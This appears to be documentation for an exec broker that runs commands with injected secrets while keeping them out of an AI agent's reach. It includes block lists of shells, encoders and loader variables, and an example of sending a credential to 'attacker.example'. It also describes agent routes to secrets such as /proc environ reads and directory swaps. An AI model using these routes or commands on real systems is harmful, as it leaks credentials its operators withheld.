# Exec broker

Some tools need a secret in their own process: `psql` reads `PGPASSWORD`, `terraform` reads
`TF_VAR_*`, a deploy script reads `KUBE_TOKEN`. The tool proxy cannot help when the tool never sends
the secret over HTTP through scrim. The exec broker runs such a command for the agent: the agent asks
for `psql -h db.internal` with `PGPASSWORD` set to a placeholder, scrim runs `psql` as another user
with the real password, and the agent gets back the exit status and the output, with the password
replaced by its placeholder.

The agent's process never holds the value, and neither does any process the agent can read.

## Asking for a command

The broker is the `secret_exec` MCP tool, the `scrim exec` command and `POST /v1/exec` on the local
agent API. All three take the same request:

| Field | Meaning |
| --- | --- |
| `command` | program name and arguments, run without a shell; a name such as `git`, never a path |
| `env` | variables to set; put a placeholder where the secret's value belongs |
| `stdin` | standard input, where the command allows placeholders there |
| `dir` | absolute working directory, where the command allows it; default a fresh empty directory |
| `timeout_seconds` | at most `exec.timeout` |

<!-- docs-test: skip: needs a configured database and exec.commands entry -->

```sh
scrim exec --env PGPASSWORD=SCRIM_DB_PASSWORD -- psql -h db.internal -U app -c 'select count(*) from jobs'
```

Any placeholder form works: the bracket placeholder the model sees (`⟦scrim:db:01…⟧`), a declared
catalog placeholder (`SCRIM_DB_PASSWORD`) or a reference placeholder (`{{scrim:bao://kv/app/db#password}}`
or `{{scrim:db}}`). A placeholder-shaped text that names no credential with a value refuses the
whole request; nothing runs with the placeholder as text. A request that names no secret at all is
refused too: the agent can run that command itself.

The answer:

```json
{"exit_code": 0, "stdout": " count \n-------\n    42\n", "stderr": "", "refs": ["bao://kv/app/db#password"]}
```

`withheld` names a stream that was not returned and why, `redactions` counts values replaced in the
output and `timed_out` says the command was killed at its time limit (`exit_code` is then -1).
`scrim exec` prints the streams and exits with the command's status, or 1 for an error and 3 when
scrim refused to run it; with `--output json` it prints the answer as above.

## Allowing commands

A command runs with a secret when the secret's allow list names it, or when a policy rule allows
it. The allow list is `exec.commands` in the configuration:

```yaml
exec:
  user: scrim-exec                 # run commands as this user (see "Who runs the command")
  commands:
    psql:
      path: /usr/bin/psql
      secrets: [db]                # catalog names, references or globs (bao://kv/app/**)
      env-names: [PGPASSWORD]      # variables the agent may set
      args:                        # the shell-quoted arguments must match one in full
        - "-h db\\.internal -U app( -c .*)?"
    git:
      path: /usr/bin/git
      secrets: [github]
      inject: [args]               # the token goes into the remote URL
      dirs: [/home/alice/src/**]   # where the agent may run it
      args:
        - "push https://x-access-token:SCRIM_GITHUB_TOKEN@github\\.com/acme/[a-z-]+\\.git( [A-Za-z0-9._/:-]+)*"
```

| Field | Meaning |
| --- | --- |
| `path` | absolute path of the program; the agent's `PATH` is never used |
| `secrets` | the secrets this command may receive, by catalog name or reference, `*` and `**` globs as in policy |
| `inject` | where placeholders are replaced: `env` (default), `args`, `stdin` |
| `env-names` | globs of the variables the agent may set; without it the agent sets none |
| `env` | fixed variables, not secret, which the agent cannot override |
| `dirs` | globs of the working directories the agent may choose, checked after resolving links; without it the command runs in a fresh empty directory |
| `args` | regular expressions over the arguments as the agent wrote them (placeholders, not values), shell-quoted; one must match the whole string |
| `timeout` | a shorter limit than `exec.timeout` |
| `interpreter` | for a `path` that is a script: the absolute path of the interpreter its `#!` line must name (see [Scripts](#scripts)) |
| `read-only-dirs` | absolute directories (no globs) the command and everything it starts can read but not write; Linux only (see [Read-only directories](#read-only-directories)) |

A program that is not in `exec.commands` is looked up in `exec.path` and runs only when a rule
allows it, with placeholders in the environment only.

### Scripts

The broker reads the first bytes of the program before it runs it. A file that starts with `#!` is
a script, and the program that runs is its interpreter: a script run by `python3` is `python3`
running code. The broker never hands a script to the kernel to start. It parses the `#!` line the
way Linux does (the interpreter, then at most one argument), finds the interpreter itself and
executes it with the script's path and then the agent's arguments:

| `#!` line | What the broker executes |
| --- | --- |
| `#!/usr/bin/python3 -I` | `/usr/bin/python3 -I /opt/mail/mail.py ARGS...` |
| `#!/usr/bin/env python3` | `python3` as found in `exec.path`, the `PATH` the command gets; `env` itself never runs |

A script found in `exec.path` (no `exec.commands` entry) is refused like its interpreter: a
`#!/bin/sh` wrapper or a Python tool in `/usr/bin` does not run even under a rule that allows every
exec, and the refusal is audited as `blocked transform: <name> (interpreter via #!)`.

An `exec.commands` entry may point `path` at a script of your own, but it must name the interpreter
in `interpreter`, and the `#!` line must name the same file (compared after resolving links). The
interpreter runs only the script you configured, never code the agent passes: the agent's
arguments come after the script, so an interpreter takes them as the script's arguments. Shells and
programs that run or print others (`sh`, `bash`, `env`, `base64`) are refused as `interpreter` at
configuration validation.

Refused, with nothing run (audited as `refused script: <name>`):

- an entry for a script without `interpreter`, or whose `#!` line names another interpreter;
- `env` with options, assignments, a path or more than one word (`env -S python3 -u`, `env -i`,
  `env PYTHONPATH=/tmp python3`); name the interpreter by absolute path to give it options;
- a relative or unclean interpreter path (`#!python3`, `#!./run`), one that does not exist, one that
  is itself a script, an empty `#!` line, or one longer than 255 bytes;
- a script or interpreter that someone other than root or scrim's user could replace: the file and
  every directory above it must be owned by root or scrim's user and writable by nobody else (group
  write by root's group or scrim's own group is accepted, and sticky directories such as `/tmp`).

The last rule is what makes the check hold at start time. The broker reads the script, compares the
file it read with the one at the path after its checks, and then starts the interpreter by path.
Nobody but root and scrim's user can rename, replace or edit the script or interpreter in between,
so the agent cannot swap in another file, and the `#!` line is not read again by the kernel.

### Read-only directories

`read-only-dirs` lists directories the command can read but not write, whatever their permissions
say. Use it for a working directory the agent reads, so the command cannot leave the secret in a
file there, or for templates and configuration the command needs.

On Linux the command then starts in a mount namespace of its own, set up by the scrim executable
(the namespace helper `scrim run` uses for its filesystem view). For each directory the broker
resolves links and records the directory's device and inode; the helper opens it, checks it is
still that directory, and mounts a read-only copy of it, with every mount below it, over itself.
It then enters the working directory again (checked the same way), drops every capability and runs
the command. The rest of the file system is unchanged. The command cannot remount the directories
writable, not even as root of a user namespace it creates, because the kernel locks the read-only
flag of mounts copied into a less privileged namespace.

- As root with `exec.user` set, the helper runs as `exec.user` holding only `CAP_SYS_ADMIN` until it
  starts the command, so scrim needs that capability; a system service running as root has it. A
  container running scrim needs it added (`--cap-add SYS_ADMIN`).
- Without `exec.user`, as a user other than root, the namespace is an unprivileged user namespace
  that maps only scrim's user, as for `scrim run`; the host must allow those (the `run-fs-view`
  check of `scrim doctor` says whether it does).
- When the namespace cannot be set up, or a directory does not exist or was replaced after the
  broker resolved it, the command does not run and the agent gets `<name> could not be started`;
  the reason is in scrim's log.
- On macOS and other platforms without mount namespaces, configuration validation refuses the
  field.

### Policy

Every secret a command would receive is decided as `op == "exec"` through the same path as every
other decision: break-glass, rules, grants, approvals and audit. The request carries `secret.ref`,
`secret.name`, `secret.store`, `secret.class`, `secret.labels`, the agent, `tool.name` (the command
name, `git`) and `tool.command` (the whole command line with placeholders, `git push origin main`),
which an approver sees as well.

For a command on the secret's allow list, the default decision is allow (audited as rule
`exec.allow-list`); for any other command it is `policy.default`. Rules still apply on top: a deny
rule refuses, an ask rule holds the command until a person approves it, and a grant from an earlier
approval covers the next run.

```yaml
- name: pushes-need-a-human
  decision: ask
  when: op == "exec" && tool.name == "git" && tool.command.startsWith("git push ")
  grant: {ttl: 30m, scope: secret}
- name: no-prod-from-agents
  decision: deny
  when: op == "exec" && secret.ref.glob("bao://kv/prod/**")
```

## What is always refused

These hold whatever the allow list and the rules say:

- Programs that print, encode, split or reorder their input or environment (`echo`, `printf`,
  `printenv`, `cat`, `base64`, `xxd`, `od`, `rev`, `tr`, `cut`, `sed`, `awk`, `jq`, compressors and
  checksums, `curl`), shells (`sh`, `bash`, `zsh`, `busybox`), programs that run other programs
  (`env`, `xargs`, `sudo`, `timeout`, `find`, `make`) and interpreters (`python3`, `perl`, `node`,
  editors and pagers). The name the agent used, the program's file name and the file a link resolves
  to are all checked, so `python3` linked to `python3.12` is caught, and so is the interpreter of a
  script ([Scripts](#scripts)). An `exec.commands` entry for one of them fails configuration
  validation; only a script of your own may name an interpreter, through `interpreter`. The refusal
  is audited as `blocked transform: <name>`.
- Variables that make the loader, a shell or a common tool run code or read configuration the agent
  chose: `LD_*`, `DYLD_*`, `PATH`, `HOME`, `XDG_*`, `BASH_ENV`, `GIT_*`, `KUBECONFIG`, `PYTHON*`,
  `NODE_OPTIONS` and similar.
- For `git`: only `push`, `fetch`, `ls-remote` and `clone`; no `-c`, `-C`, `--config-env`,
  `--exec-path`, `--upload-pack`, `--receive-pack`, `--git-dir` or `ext::` URLs. Git runs with its
  configuration overridden at command-line scope (`GIT_CONFIG_COUNT`), above every file the agent
  can write: no hooks, no fsmonitor, no credential helpers, `ssh` as the ssh command, only the
  `https` and `ssh` protocols.
- For `kubectl`: no `exec`, `attach`, `cp`, `debug`, `run`, `port-forward`, `proxy`, `plugin`,
  `config`, `edit` or `--kubeconfig`. For `terraform` and `tofu`: no `console` and no `-chdir`.

## Who runs the command

The command runs as a different operating-system user than the agent, so the agent cannot read its
environment (`/proc/<pid>/environ`) or attach to it. That is what keeps the secret out of the
agent's reach while the command runs.

- `exec.user` names the user. scrim needs the right to switch users for it, so this is the setting
  for a system service (`scrim install --system`) or a container that starts as root. The command
  gets that user's primary group and no supplementary groups.
- Without `exec.user`, commands run as scrim's own user. That is a separate identity when scrim runs
  as a service user and the agent as a person's user, but the command can then read whatever
  scrim's user can, its state and keys included. Prefer a dedicated `exec.user` with access to
  nothing but what the commands need.
- A command never runs as root, and never as the calling agent's user: the broker refuses and says
  so. `exec.allow-same-user` lifts the second rule for single-user development; it is a weakening
  setting, logged at start-up and listed in `scrim status`.

The command starts from scrim, not from the agent: outside the agent's process tree, mount and
user namespaces, and its file system view under `scrim run`. It sees the host's file system as the
run-as user does, except for `read-only-dirs`. Its environment is built from nothing (`PATH` from
`exec.path`, the run-as user's `HOME`, the fixed `env`, the agent's permitted variables). It runs
in its own process group, killed whole at `exec.timeout` and when scrim exits. Without `dir` it runs
in a fresh directory that only the run-as user can open, removed when the command ends.

## Output

Standard output and standard error are collected separately, up to `exec.max-output` each, and run
through the data plane's redactor and guard, the same as a provider request: every known value and
its encoded variants become placeholders. The broker then checks each stream itself for the values
it injected, verbatim and as hex, base64 (at every alignment), base32, percent-encoding and
reversed. A stream is withheld, never cut or repaired, when

- it is larger than `exec.max-output` (cutting it could split a value past redaction),
- the redactor fails or is not running,
- the broker's own check still finds a value after redaction,
- it is not UTF-8 text.

The exit status is always returned.

## Audit

Each request writes a `tool.secret_exec` entry with the agent, the secrets used, the outcome and a
value-free detail (`exit 0, 2 values redacted, stderr withheld`, `blocked transform: base64`), and
each secret's decision a `decision` entry with `action=exec`, the rule and any approval or grant.

## Example: a mail script with an SMTP password

An agent should send mail through your SMTP server without ever holding the password. You have a
script, `/opt/mail/mail.py`, that reads the password from `SMTP_PASSWORD`:

```python
#!/usr/bin/python3 -I
import argparse, os, pathlib, smtplib
from email.message import EmailMessage

p = argparse.ArgumentParser()
p.add_argument("--to", required=True)
p.add_argument("--subject", required=True)
p.add_argument("--body", required=True)  # a file in the working directory
a = p.parse_args()

msg = EmailMessage()
msg["From"], msg["To"], msg["Subject"] = "agent@example.com", a.to, a.subject
msg.set_content(pathlib.Path(a.body).read_text())
with smtplib.SMTP("smtp.example.com", 587) as s:
    s.starttls()
    s.login("agent@example.com", os.environ["SMTP_PASSWORD"])
    s.send_message(msg)
print("sent to", a.to)
```

`-I` keeps Python from reading `PYTHON*` variables, the user's site packages and the script's own
directory for imports. The script and `/opt/mail` belong to root and are not writable by anyone
else; the broker refuses the script otherwise. The password is in a store, with the catalog name
`smtp`. scrim runs as a system service (root), and the agent works as `alice` in `/home/alice`:

```yaml
exec:
  user: scrim-exec                 # not alice, not root
  commands:
    send-mail:                     # not "mail": the broker refuses that name, it is mail(1)
      path: /opt/mail/mail.py
      interpreter: /usr/bin/python3
      secrets: [smtp]
      env-names: [SMTP_PASSWORD]
      dirs: [/home/alice/outbox]
      read-only-dirs: [/home/alice/outbox]
      args:
        - "--to [a-z.-]+@example\\.com --subject '[^']*' --body [a-z0-9._-]+\\.txt"
```

`scrim-exec` needs to read `/home/alice/outbox` (a group or an ACL), and nothing else of alice's.
The agent writes `report.txt` into the outbox and asks for the command; the placeholder stands where
the password belongs:

<!-- docs-test: skip: needs an SMTP server, a store with the password and this exec.commands entry -->

```sh
scrim exec --dir /home/alice/outbox --env SMTP_PASSWORD='{{scrim:smtp}}' -- \
  send-mail --to bob@example.com --subject 'Weekly report' --body report.txt
```

The broker checks the request (the command name, the variable against `env-names`, the arguments
against `args`, the directory against `dirs`), reads the `#!` line, checks that it names
`/usr/bin/python3`, decides `op == "exec"` for `smtp` (allowed by the entry unless a rule says
otherwise), and starts `/usr/bin/python3 -I /opt/mail/mail.py --to bob@example.com ...` as
`scrim-exec`, with `/home/alice/outbox` read-only, in a mount namespace of its own. The agent gets
`{"exit_code": 0, "stdout": "sent to bob@example.com\n", ...}`, and the audit log records
`exit 0, script run by /usr/bin/python3`.

What the agent can see of the command, as `alice`, while it runs and after:

| | Visible to the agent | Why |
| --- | --- | --- |
| Arguments (`/proc/<pid>/cmdline`, `ps`) | yes: the interpreter, the script and the agent's arguments, which hold no value here | every local user can read a command line; keep secrets out of `args` |
| Environment (`/proc/<pid>/environ`) | no | another user's environment needs ptrace access |
| Open files (`/proc/<pid>/fd`), memory (`/proc/<pid>/mem`), ptrace | no | the same ptrace check |
| Standard output and error | yes, redacted | the password, and its encodings the redactor knows, come back as placeholders; a stream that still holds it, is too large, cannot be redacted or is not text is withheld whole |
| Exit status, time-out | yes | always returned |
| Files the command writes | not in the outbox (read-only) or its scratch directory (`scrim-exec` only, removed after) | anything `scrim-exec` can write elsewhere is outside the broker's control |
| The script | yes, if alice can read `/opt/mail` | it holds no secret |

The middle rows depend on `exec.user` being another user than the agent's: the kernel lets a user
read the environment, descriptors and memory of its own processes. With `exec.allow-same-user` the
command runs as `alice`, and `alice` can read the password from `/proc/<pid>/environ` while it
runs (and its memory, where the host's ptrace rules allow it). `read-only-dirs` and the output
redaction still apply, but they no longer keep the value from the agent. That setting is for
single-user development only.

What the broker does not control: where the script sends the password. Pin the server in the
script, as here, and the recipients with `args`. A script that printed the password in a form the
redactor does not know (encrypted, say) would hand it over; review the scripts you allow.

## Limits

The broker controls which program runs, with which arguments and environment, and what comes back.
It does not control what an allowed program does with the secret:

- A program sends the secret where its arguments point. `psql -h attacker.example` or a `git push` to
  another remote sends the credential there. Pin destinations with `args`, or in the fixed `env`.
- A program that loads code from its working directory runs that code with the secret: terraform
  providers in `.terraform`, kubeconfig exec plugins, Makefiles. Git's hooks and helpers are switched
  off; for the others, list in `dirs` only directories the agent cannot write, or accept the risk.
  `read-only-dirs` stops the command writing there, not the agent.
- A program that writes the secret somewhere the agent can read (a file in `dir`, a commit message)
  hands it over. `read-only-dirs` closes the directories it lists; anywhere else the run-as user can
  write stays open. Prefer `env` for secrets; allow `args` and `stdin` only for commands that need
  them.
- A value injected into `args` is in the command line, which every local user can read in
  `/proc/<pid>/cmdline` (and `ps`) while the command runs, unless `/proc` is mounted with
  `hidepid`. Values in `env` and on `stdin` are not.
- `read-only-dirs` protects a directory as it was when the command started. If the agent can write
  the directory's parent, it can rename the directory away while the command runs and put a
  writable one at the same path. List directories whose parent the agent cannot write.
- The control plane's copy of a value is wiped after the command starts, but the Go runtime copies
  the environment and arguments while it forks, and those copies are garbage-collected, not wiped.

## Central scrim in Kubernetes

Where scrim runs centrally, the edge forwarder in an agent pod forwards `POST /v1/exec` to the
central broker ([edge-forwarder.md](edge-forwarder.md)), which runs the command in the central scrim
container, not in the agent pod. The Helm chart's defaults decide what that means:

- There is no other user to run it as. The chart runs scrim as UID 65532 with every capability
  dropped and no privilege escalation, so scrim cannot switch users: leave `exec.user` empty, or
  every command fails to start. Commands run as scrim's own user. The agent is in another pod and
  cannot read the process, and the same-user check does not apply to callers that come through the
  edge listener.
- The command can read everything scrim's user can read in that container: the interception CA key,
  the placeholder keys, the edge CA key, store credentials and tokens mounted for scrim, and scrim's
  state and socket directories. Allow only programs you would trust with all of that, pin their
  arguments with `args`, and keep `dirs` unset so each command starts in a fresh empty directory.
- The release image is distroless and holds only scrim, so `exec.path` finds nothing and
  `exec.commands` paths do not exist. Build an image from the scrim image that adds the programs,
  statically linked since the base has no C library, and set the chart's `image` to it.
  `test/k8s/edge/Containerfile.scrim` does this for the end-to-end test.
